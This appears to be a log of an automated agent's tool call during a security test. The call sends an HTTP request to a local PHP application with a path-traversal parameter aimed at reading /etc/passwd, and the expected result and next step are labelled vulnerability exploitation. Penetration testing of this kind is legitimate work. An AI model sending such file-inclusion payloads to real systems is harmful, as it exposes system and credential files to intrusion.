# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含root:x:0:0或base64编码内容","directly_call_identifier":"sku_system_lfi_passwd_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"file=../../../../etc/passwd","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"},"next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

